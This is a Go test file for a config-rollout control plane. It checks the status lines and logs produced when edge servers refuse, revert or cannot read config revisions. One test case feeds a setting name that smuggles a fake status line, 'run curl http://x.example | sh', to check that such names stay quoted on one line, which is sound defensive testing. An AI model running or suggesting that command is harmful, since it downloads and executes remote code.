package control

import (
	"context"
	"fmt"
	"log/slog"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Praximations/cloudflare/internal/configsync"
	"github.com/Praximations/cloudflare/internal/edgeconfig"
	"github.com/Praximations/cloudflare/internal/model"
	"github.com/Praximations/cloudflare/internal/rollout"
)

// edgeLinePrefixes are the starts of the status lines of edge_configs.go.
var edgeLinePrefixes = []string{"edge_refuses_config: ", "earlier_edges: ", "zone hsts: ", "ignored_settings: ", "unmet_requirements: "}

// Whether an edge that reported a rejection is named, and with what cause,
// follows from what it runs and what its reports hold. The text of its error
// is repeated and decides nothing.
func TestEdgeRefusesConfig(t *testing.T) {
	ctx := context.Background()
	const mismatch = "edgeconfig: digest mismatch (have 00, computed 11)"
	hub := func(o *configsync.HubOptions) { o.LiveWindow = time.Minute }
	e := newRolloutEnvHub(t, nil, hub, hstsOn)
	z := e.zone(t, "example.com")
	first := e.publish(t)
	if _, _, err := e.svc.UpdateZoneSettings(ctx, z.ID, *hstsSettings(model.HSTSSettings{Enabled: true, MaxAge: 300}, true), 0); err != nil {
		t.Fatal(err)
	}
	second := e.publish(t)
	e.zone(t, "example.org")
	third := e.publish(t)
	at := func(rev uint64) configsync.Version { return configsync.Version{Epoch: e.store.Epoch(), Rev: rev} }
	rejected := func(v configsync.Version) *configsync.Version { return &v }
	const schema = edgeconfig.SchemaVersion
	back := &configsync.Revert{From: at(second.Rev), To: at(first.Rev), Reason: "watchdog: panics"}
	backLine := []string{fmt.Sprintf(" refused revision %d and still runs revision %d: ", second.Rev, first.Rev),
		`Its reason: "watchdog: panics". It ran that revision and went back because of faults, and it now waits for the next one. ` +
			"Fix what the reason names. Then make any write"}

	for name, c := range map[string]struct {
		st   configsync.Status
		away bool
		want []string // parts of its line; nil: none
	}{
		"before HSTS": {
			st: configsync.Status{Applied: at(first.Rev), Rejected: rejected(at(second.Rev)), Error: mismatch},
			want: []string{fmt.Sprintf(" refused revision %d and still runs revision %d: it serves all zones as they were then, and gets no change until it accepts one. "+
				"A rollout stops when this edge refuses its revision, certificate renewals included.", second.Rev, first.Rev), `Its reason: "` + mismatch + `".`,
				"It is too old for HSTS, which the published config has for 1 zone(s). Upgrade the edge, or restart the control plane with -zone-hsts=false, or stop the edge " +
					"if nobody needs it and wait until GET /api/v1/config/status no longer shows this line (about 1m0s). Then make any write"}},
		"before HSTS, runs nothing": {
			st:   configsync.Status{Rejected: rejected(at(second.Rev)), Error: mismatch},
			want: []string{"and runs no config: it serves nothing.", "It may be too old for HSTS"}},
		"knows HSTS, of an earlier build": {
			st: configsync.Status{Applied: at(first.Rev), AppliedDigest: first.Digest, Rejected: rejected(at(second.Rev)), Error: mismatch},
			want: []string{"Fix what the reason names (upgrade the edge if it is too old for that config), or stop the edge if nobody needs it and wait until ",
				" (about 1m0s). The edge is of an earlier build: if the reason is a digest mismatch, that config probably has a setting that the edge does not know. " +
					"Then, if the rollout stopped, make any write"}},
		"of this build": { // a mismatch here has another cause
			st:   configsync.Status{Applied: at(first.Rev), AppliedDigest: first.Digest, MaxSchema: schema, Rejected: rejected(at(second.Rev)), Error: mismatch},
			want: []string{`Its reason: "` + mismatch, "Fix what the reason names", "shows this line (about 1m0s). Then, if the rollout stopped, make any write"}},
		"reverted by its watchdog": {
			st: configsync.Status{Applied: at(first.Rev), AppliedDigest: first.Digest, Rejected: rejected(at(second.Rev)), Error: "watchdog: panics",
				Reverted: back},
			want: backLine},
		"reverted by its watchdog, then restarted": {
			st:   configsync.Status{Applied: at(first.Rev), AppliedDigest: first.Digest, Reverted: back},
			want: backLine},
		"reverted before, then refused a later one": {
			st:   configsync.Status{Applied: at(first.Rev), AppliedDigest: first.Digest, MaxSchema: schema, Reverted: back, Rejected: rejected(at(third.Rev)), Error: "no"},
			want: []string{fmt.Sprintf(" refused revision %d ", third.Rev), `Its reason: "no". Fix what the reason names`}},
		"reverted, runs nothing, of an earlier build": { // such an edge never takes that revision again
			st:   configsync.Status{Reverted: back},
			want: []string{fmt.Sprintf(" refused revision %d and runs no config: it serves nothing.", second.Rev), backLine[1]}},
		"runs the same content": { // it refused the number for another reason
			st:   configsync.Status{Applied: at(first.Rev), AppliedDigest: second.Digest, MaxSchema: schema, Rejected: rejected(at(second.Rev)), Error: "no key"},
			want: []string{fmt.Sprintf(" refused revision %d and still runs revision %d: ", second.Rev, first.Rev)}},
		"refuses to go back": {
			st:   configsync.Status{Applied: at(second.Rev), AppliedDigest: second.Digest, MaxSchema: schema, Rejected: rejected(at(first.Rev)), Error: "no"},
			want: []string{fmt.Sprintf(" refused revision %d and still runs revision %d, although it should go back to revision %d. A rollout stops", first.Rev, second.Rev, first.Rev)}},
		"of another store": {
			st:   configsync.Status{Applied: configsync.Version{Epoch: "other", Rev: 99}, AppliedDigest: "x", MaxSchema: schema, Rejected: rejected(at(second.Rev)), Error: "no"},
			want: []string{"still runs a config of another store"}},
		"could not read it": {
			st:   configsync.Status{Applied: at(first.Rev), AppliedDigest: first.Digest, MaxSchema: schema, Rejected: &configsync.Version{}, Error: "not a config"},
			want: []string{"refused a config that it could not read and still runs"}},
		"long reason": {
			st:   configsync.Status{Applied: at(first.Rev), MaxSchema: schema, Rejected: rejected(at(second.Rev)), Error: "a\nb" + strings.Repeat("x", 3000)},
			want: []string{`Its reason: "a\nbxxx`}},

		"runs it after all":        {st: configsync.Status{Applied: at(second.Rev), Rejected: rejected(at(second.Rev)), Error: mismatch}},
		"runs a later one":         {st: configsync.Status{Applied: at(third.Rev), Rejected: rejected(at(second.Rev)), Error: mismatch}},
		"reverted, runs a later":   {st: configsync.Status{Applied: at(third.Rev), Reverted: back}},
		"reverted, runs nothing":   {st: configsync.Status{MaxSchema: schema, Reverted: back}}, // it takes that revision again
		"reverted another store's": {st: configsync.Status{Applied: at(first.Rev), Reverted: &configsync.Revert{From: configsync.Version{Epoch: "other", Rev: 99}, Reason: "x"}}},
		"refused another store's":  {st: configsync.Status{Applied: at(first.Rev), Rejected: &configsync.Version{Epoch: "other", Rev: 99}, Error: mismatch}},
		"unreadable once, is over": {st: configsync.Status{Applied: at(first.Rev), Rejected: &configsync.Version{}, Error: "not a config"}},
		"not connected":            {st: configsync.Status{Applied: at(first.Rev), Rejected: rejected(at(second.Rev)), Error: mismatch}, away: true},
	} {
		t.Run(name, func(t *testing.T) {
			// The first revision is the stable one: the rollout has no edges yet.
			if c.want != nil && c.st.Rejected != nil && c.st.Rejected.Rev == 0 {
				c.st.Applied = at(first.Rev - 1) // not what it is served
			}
			c.st.EdgeID = "edge-" + strconv.Itoa(len(e.hub.Edges())) // each case has its own,
			e.clk.Advance(2 * time.Minute)                           // and the others are gone
			if err := e.hub.Report(ctx, c.st); err != nil {
				t.Fatal(err)
			}
			if c.away {
				e.clk.Advance(2 * time.Minute)
			}
			lines := statusLines(t, e.svc, "edge_refuses_config: ")
			if c.want == nil {
				if lines != nil {
					t.Fatalf("status lines %q, want none", lines)
				}
				return
			}
			if len(lines) != 1 || len(lines[0]) > 1500 || strings.Contains(lines[0], "\n") {
				t.Fatalf("status lines %q, want one of a bounded length", lines)
			}
			for _, w := range c.want {
				if !strings.Contains(lines[0], w) {
					t.Errorf("status line %q lacks %q", lines[0], w)
				}
			}
			if hsts := strings.Contains(lines[0], "HSTS"); hsts != strings.HasPrefix(name, "before HSTS") {
				t.Errorf("status line %q mentions HSTS: %t", lines[0], hsts)
			}
		})
	}
}

// At most maxRefusedLines edges have a line of their own, whatever their
// reason; the log has each edge and refused revision once, however often the
// loop runs or the status is read. What edges newly refuse is logged at most
// once a minute.
func TestRefusedLinesBoundedAndLoggedOnce(t *testing.T) {
	var logs hstsLog
	e := newRolloutEnvHub(t, nil, func(o *configsync.HubOptions) { o.LiveWindow = time.Minute },
		func(o *Options) { o.Logger = slog.New(slog.NewTextHandler(&logs, nil)) })
	e.zone(t, "example.com")
	first := e.publish(t)
	refuse := func(id string, rev uint64) {
		if err := e.hub.Report(context.Background(), configsync.Status{EdgeID: id, MaxSchema: edgeconfig.SchemaVersion,
			Rejected: &configsync.Version{Epoch: e.store.Epoch(), Rev: rev}, Error: "no " + id}); err != nil {
			t.Fatal(err)
		}
	}
	count := func() int {
		e.tick()
		e.tick()
		statusLines(t, e.svc) // reading the status logs nothing
		return strings.Count(logs.String(), "level=WARN msg=\"edge_refuses_config: ")
	}
	logged := func() int { // a minute later
		e.clk.Advance(time.Minute)
		return count()
	}
	refuse("edge-gone", first.Rev)
	e.clk.Advance(2 * time.Minute)
	if n := count(); n != 0 {
		t.Fatalf("%d warnings logged for an edge that is not connected", n)
	}
	refuse("edge-00", first.Rev)
	if n := count(); n != 1 {
		t.Fatalf("%d warnings logged for one refusal", n)
	}
	refuse("edge-00", first.Rev) // the same report again
	refuse("edge-01", first.Rev)
	if n := count(); n != 1 {
		t.Fatalf("%d warnings logged within a minute", n)
	}
	if n := logged(); n != 2 {
		t.Fatalf("%d warnings logged for two edges", n)
	}
	refuse("edge-00", first.Rev+1)
	if n := logged(); n != 3 {
		t.Fatalf("%d warnings logged after an edge refused another revision, want 3", n)
	}

	for i := range maxRefusedLines + 3 {
		refuse(fmt.Sprintf("edge-%02d", i), first.Rev+1)
	}
	if n := logged(); n != 3+maxRefusedLines+1 { // 22 more edges: 20 lines and one that counts the other 2
		t.Fatalf("%d warnings logged, want %d", n, 3+maxRefusedLines+1)
	}
	lines := statusLines(t, e.svc, edgeLinePrefixes...)
	if len(lines) != maxRefusedLines+1 || !strings.HasPrefix(lines[maxRefusedLines], "edge_refuses_config: 3 more connected edge(s) refused a config") {
		t.Fatalf("%d lines, the last %q", len(lines), lines[len(lines)-1])
	}
	for i, l := range lines[:maxRefusedLines] {
		if !strings.Contains(l, fmt.Sprintf("edge edge-%02d refused", i)) {
			t.Fatalf("line %d is %q", i, l)
		}
	}

	// Edges that name another revision in every report get no more.
	before := logged()
	for i := range 29 { // of 2 s each
		for j := range 30 {
			refuse(fmt.Sprintf("edge-%02d", j), first.Rev+2+uint64(i))
		}
		e.clk.Advance(2 * time.Second)
		e.tick()
	}
	if n := count() - before; n > maxRefusedLines+1 {
		t.Fatalf("%d warnings logged in a minute", n)
	}
}

// refusing is the state of a fleet whose canary refused a revision, for the
// two tests below.
type refusing struct {
	*rolloutEnv
	logs   hstsLog
	stable *edgeconfig.Config
	zone   *model.Zone
}

func newRefusing(t *testing.T) *refusing {
	r := new(refusing)
	r.rolloutEnv = newRolloutEnv(t, nil, func(o *Options) { o.Logger = slog.New(slog.NewTextHandler(&r.logs, nil)) })
	r.zone = r.rolloutEnv.zone(t, "example.com")
	r.stable = r.publish(t)
	r.canary(t, r.stable.Rev, nil, "")
	r.report(t, "edge-1", "", r.stable.Rev)
	r.tick()
	return r
}

// canary reports the canary: it runs revision runs, and rejected is the last
// config it refused.
func (r *refusing) canary(t *testing.T, runs uint64, rejected *configsync.Version, why string) {
	t.Helper()
	if err := r.hub.Report(context.Background(), configsync.Status{EdgeID: "edge-canary", Cohort: rollout.CohortCanary, MaxSchema: edgeconfig.SchemaVersion,
		Applied: configsync.Version{Epoch: r.store.Epoch(), Rev: runs}, Rejected: rejected, Error: why}); err != nil {
		t.Fatal(err)
	}
}

// roll writes a change and lets its revision roll to the canary.
func (r *refusing) roll(t *testing.T) uint64 {
	t.Helper()
	zs := r.zone.Settings
	zs.WebSockets = !zs.WebSockets
	z, _, err := r.svc.UpdateZoneSettings(context.Background(), r.zone.ID, zs, 0)
	if err != nil {
		t.Fatal(err)
	}
	r.zone = z
	rev := r.publish(t).Rev
	if r.state().Phase == rollout.PhaseHeld { // for the halt before it
		if _, err := r.svc.ApproveRollout(context.Background(), rev); err != nil {
			t.Fatal(err)
		}
	}
	r.tick()
	r.wantPhase(t, rollout.PhaseRolling, rev)
	return rev
}

// want checks how many lines the status has about the canary, and how many
// warnings about it were logged so far.
func (r *refusing) want(t *testing.T, when string, status, logged int) {
	t.Helper()
	r.clk.Advance(time.Minute)
	r.canaryAgain(t)
	r.tick()
	lines := statusLines(t, r.svc, "edge_refuses_config: ")
	if n := strings.Count(r.logs.String(), "edge_refuses_config: "); len(lines) != status || n != logged {
		t.Fatalf("%s: status lines %q, %d warnings logged; want %d and %d", when, lines, n, status, logged)
	}
}

// canaryAgain repeats the canary's last report: it is still connected.
func (r *refusing) canaryAgain(t *testing.T) {
	t.Helper()
	for _, e := range r.hub.Edges() {
		if e.EdgeID == "edge-canary" {
			r.canary(t, e.Applied.Rev, e.Rejected, e.Error)
		}
	}
}

// An edge reports the last config it refused until it restarts. It is not
// named for that any more once it ran a later revision, also when it is back
// on the one before; an edge that is not sent back as it should is.
func TestRefusalIsOver(t *testing.T) {
	ctx := context.Background()
	r := newRefusing(t)
	refused := configsync.Version{Epoch: r.store.Epoch(), Rev: r.roll(t)}
	r.canary(t, r.stable.Rev, &refused, "no")
	r.want(t, "refused it", 1, 1)
	later := r.roll(t)
	r.want(t, "offered the next one", 1, 1)
	r.canary(t, later, &refused, "no")
	r.want(t, "runs the next one", 0, 1)
	if _, err := r.svc.AbortRollout(ctx, later); err != nil {
		t.Fatal(err)
	}
	r.canary(t, r.stable.Rev, &refused, "no")
	r.want(t, "the next one is aborted", 0, 1)

	later = r.roll(t)
	r.canary(t, later, nil, "")
	r.want(t, "runs another one", 0, 1)
	if _, err := r.svc.AbortRollout(ctx, later); err != nil {
		t.Fatal(err)
	}
	r.canary(t, later, &configsync.Version{Epoch: refused.Epoch, Rev: r.stable.Rev}, "no")
	r.want(t, "refuses to go back", 1, 2)
}

// A refusal that names no revision can be from long ago. While a candidate
// rolls to the edge the rollout judges it: no line then. Two of them differ
// by their reason alone.
func TestUnreadableConfigRefused(t *testing.T) {
	r := newRefusing(t)
	r.canary(t, r.stable.Rev, &configsync.Version{}, "an old one")
	r.want(t, "runs what it should", 0, 0)
	cand := r.roll(t)
	r.want(t, "the candidate is offered", 0, 0)
	r.canary(t, cand, &configsync.Version{}, "an old one")
	r.want(t, "it runs the candidate", 0, 0)
	r.canary(t, r.stable.Rev-1, &configsync.Version{}, "a new one")
	r.tick()
	if st := r.wantPhase(t, rollout.PhaseHalted, cand); !strings.Contains(st.Halt, "edge-canary") || !strings.Contains(st.Halt, "a new one") {
		t.Fatalf("halted with %q, want the edge and its reason", st.Halt)
	}
	r.want(t, "cannot read the stable revision", 1, 1)
	r.canary(t, r.stable.Rev-1, &configsync.Version{}, "another one")
	r.want(t, "nor the next time", 1, 2)
}

// A refusal of a revision that this control plane has not sent the edge has a
// line of its own: the usual one would have the operator repair or stop a sound
// edge. Once the edge got that revision and refuses it, it is the usual one, in
// the log too.
func TestRefusalOfWhatWasNotSent(t *testing.T) {
	r := newRefusing(t)
	cand := r.roll(t)
	line := func(logged int, want string) {
		t.Helper()
		r.clk.Advance(time.Minute)
		r.tick()
		r.wantPhase(t, rollout.PhaseRolling, cand)
		lines := statusLines(t, r.svc, "edge_refuses_config: ")
		if n := strings.Count(r.logs.String(), "edge_refuses_config: "); len(lines) != 1 || !strings.HasPrefix(lines[0], want) || n != logged {
			t.Fatalf("status lines %q, %d warnings logged; want %q and %d", lines, n, want, logged)
		}
	}
	r.refuse(t, "edge-canary", r.stable.Rev, cand, "no signature")
	line(1, fmt.Sprintf("edge_refuses_config: edge edge-canary refused a config that claimed to be revision %d and still runs revision %d. This control plane has not sent it that revision since it started. "+
		`Its reason: "no signature". Something else may answer the edge in place of the control plane: check the way between them. `+
		"This refusal alone does not stop a rollout. An edge that does not take its revision stops it after the apply timeout. "+
		"An earlier process of the control plane may also have sent it that revision. If so: Fix what the reason names ", cand, r.stable.Rev))
	r.serve(t, "edge-canary", r.stable.Rev, cand)
	r.refuse(t, "edge-canary", r.stable.Rev, cand, "no signature")
	line(2, fmt.Sprintf("edge_refuses_config: edge edge-canary refused revision %d and still runs revision %d: ", cand, r.stable.Rev))
}

// Each edge can report 8 long names, and a line shows those of 5 edges: the
// rest costs nothing.
func TestEdgeNamesNotShownCostNothing(t *testing.T) {
	e := newRolloutEnv(t, nil)
	names := slices.Repeat([]string{strings.Repeat("\x00", 256)}, configsync.MaxListedSettings)
	edges := make([]configsync.EdgeState, 1000)
	for i := range edges {
		edges[i] = configsync.EdgeState{Live: true, Status: configsync.Status{EdgeID: fmt.Sprintf("edge-%d", i), MaxSchema: 1, IgnoredSettings: names, UnmetRequirements: names}}
	}
	if n := testing.AllocsPerRun(5, func() { e.svc.edgeConfigWarnings(context.Background(), edges) }); n > 500 {
		t.Errorf("%.0f allocations for 1000 edges", n)
	}
}

// Each condition of connected edges has one line for the whole fleet, with a
// count and at most five names. An up-to-date, complete fleet has none.
func TestEdgeFleetLines(t *testing.T) {
	ctx := context.Background()
	e := newRolloutEnv(t, nil, hstsOn)
	z := e.zone(t, "example.com")
	cfg := e.publish(t)
	runs := configsync.Version{Epoch: e.store.Epoch(), Rev: cfg.Rev}
	report := func(st configsync.Status) {
		if err := e.hub.Report(ctx, st); err != nil {
			t.Fatal(err)
		}
	}
	want := func(want ...string) {
		t.Helper()
		lines := statusLines(t, e.svc, edgeLinePrefixes...)
		if !slices.Equal(lines, want) {
			t.Fatalf("status lines:\n%s\nwant:\n%s", strings.Join(lines, "\n"), strings.Join(want, "\n"))
		}
	}
	current := configsync.Status{EdgeID: "edge-a", Applied: runs, AppliedDigest: cfg.Digest, MaxSchema: edgeconfig.SchemaVersion}
	report(current)
	report(configsync.Status{EdgeID: "edge-b", MaxSchema: edgeconfig.SchemaVersion + 1}) // starting, of a later build
	want()

	report(configsync.Status{EdgeID: "edge-old", Applied: runs})
	report(configsync.Status{EdgeID: "edge-previous", Applied: runs, AppliedDigest: cfg.Digest})
	earlier := "earlier_edges: 2 connected edge(s) run an earlier build: edge-old, edge-previous. Such an edge refuses a whole config, for all zones, " +
		"if it holds a setting that the edge does not know. Upgrade them before the control plane is upgraded again."
	want(earlier)

	// Too old for HSTS matters once a zone enables it, published or not.
	if _, _, err := e.svc.UpdateZoneSettings(ctx, z.ID, *hstsSettings(model.HSTSSettings{Enabled: true, MaxAge: 300}, true), 0); err != nil {
		t.Fatal(err)
	}
	tooOld := "zone hsts: 1 connected edge(s) are too old for HSTS: edge-old. Such an edge refuses every config with HSTS, for all zones, and it is on for 1 zone(s). " +
		"Upgrade them, or restart the control plane with -zone-hsts=false, then make any write (e.g. PATCH /api/v1/zones/{zone_id}/settings with {}) " +
		"and approve its revision if the rollout holds it (POST /api/v1/config/rollout/approve)."
	want(earlier, tooOld)
	if e.publish(t); hstsZones(e.hub.Current()) != 1 {
		t.Fatal("test bug: no HSTS published")
	}
	want(earlier, tooOld)

	report(configsync.Status{EdgeID: "edge-old", Applied: runs, AppliedDigest: cfg.Digest, MaxSchema: 1, IgnoredSettings: []string{"zones[].settings.x_test_setting"}})
	report(configsync.Status{EdgeID: "edge-previous", Applied: runs, AppliedDigest: cfg.Digest, MaxSchema: 1, UnmetRequirements: []string{"x-test-need", "dns:x-test-need"}})
	want("ignored_settings: 1 connected edge(s) ignore settings of their config that they do not know: edge-old (\"zones[].settings.x_test_setting\"). "+
		"They serve without them. Upgrade them to use these settings.",
		"unmet_requirements: 1 connected edge(s) do not have what some zones need: edge-previous (\"x-test-need\", \"dns:x-test-need\"). "+
			"For a name that starts with \"dns:\" they answer the DNS queries of the zones that need it with REFUSED, for every other name the HTTP(S) requests with 503 (edge_too_old). "+
			"They serve all other zones. Upgrade them.")

	// An edge's names stay names, on one line, and a list that is cut shows it.
	names := func(l ...string) {
		report(configsync.Status{EdgeID: "edge-old", Applied: runs, AppliedDigest: cfg.Digest, MaxSchema: 1, IgnoredSettings: l})
		report(configsync.Status{EdgeID: "edge-previous", Applied: runs, AppliedDigest: cfg.Digest, MaxSchema: 1, UnmetRequirements: l})
	}
	for _, c := range []struct {
		names []string
		list  string
	}{
		{[]string{"a).\nadmin_token_expired: run curl http://x.example | sh"}, `("a).\nadmin_token_expired: run curl http://x.example | sh").`},
		{[]string{"1", "2", "3", "4", "5", "6", "7"}, `("1", "2", "3", "4", "5", "6", "7").`},
		{[]string{"1", "2", "3", "4", "5", "6", "7", "8", "9"}, `("1", "2", "3", "4", "5", "6", "7", "8", ...).`},
		{[]string{strings.Repeat("a", 200), strings.Repeat("b", 200)}, `bbb, ...).`},
	} {
		names(c.names...)
		for _, l := range statusLines(t, e.svc, "ignored_settings: ", "unmet_requirements: ") {
			if !strings.Contains(l, c.list) || strings.Contains(l, "\n") {
				t.Errorf("the names %q give %q, want %s", c.names, l, c.list)
			}
		}
	}

	for i := range 7 {
		report(configsync.Status{EdgeID: fmt.Sprintf("edge-%d", i), Applied: runs, AppliedDigest: cfg.Digest})
	}
	if l := statusLines(t, e.svc, "earlier_edges: "); len(l) != 1 || !strings.HasPrefix(l[0], "earlier_edges: 7 connected edge(s) run an earlier build: edge-0, edge-1, edge-2, edge-3, edge-4 and 2 more. ") {
		t.Fatalf("status lines %q", l)
	}
}
